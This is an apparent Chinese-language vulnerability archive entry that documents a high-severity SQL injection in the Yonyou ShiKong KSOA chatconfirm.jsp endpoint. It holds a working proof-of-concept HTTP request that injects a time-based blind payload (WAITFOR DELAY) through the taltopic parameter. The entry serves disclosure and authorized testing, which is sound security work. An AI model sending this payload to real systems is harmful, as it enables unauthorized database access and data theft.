---
title: 用友-时空KSOA chatconfirm 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友时空KSOA
published: '2025-12-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10514.html
biupoc_url: https://poc.biu.life/ti/YOI8r3PuTHV1O0FWtr4riohBGdOIsHTv-CEgRuoHT5pQri2pEILyOG2AFLff_7kuU6CpQIh4p598UXdjxtz6ySOycT_ikHqwwU96M581
references:
- https://www.ddpoc.com/DVB-2025-10514.html
- https://cn-sec.com/archives/4798171.html
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://www.ddpoc.com/poc/DVB-2023-4909.html
- https://cn-sec.com/archives/tag/%E6%97%B6%E7%A9%BAksoa
---

# 用友-时空KSOA chatconfirm 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YOI8r3PuTHV1O0FWtr4riohBGdOIsHTv-CEgRuoHT5pQri2pEILyOG2AFLff_7kuU6CpQIh4p598UXdjxtz6ySOycT_ikHqwwU96M581) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友时空KSOA
- **收录日期**：2025-12-19
- **PoC 状态**：Public

## 描述

用友-时空KSOA chatconfirm 存在SQL注入漏洞，未经授权攻击者可构造特殊请求获取系统内部数据

## PoC

```http
GET /luntan/chatconfirm.jsp?taltopic=%27%3bWAITFOR+DELAY+%270%3a0%3a3%27-- HTTP/1.1
Host:
```

独立文件：[`pocs/2025/2025_用友-时空ksoa-chatconfirm-存在sql注入漏洞.http`](../../pocs/2025/2025_用友-时空ksoa-chatconfirm-存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10514.html
- https://cn-sec.com/archives/4798171.html
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://www.ddpoc.com/poc/DVB-2023-4909.html
- https://cn-sec.com/archives/tag/%E6%97%B6%E7%A9%BAksoa
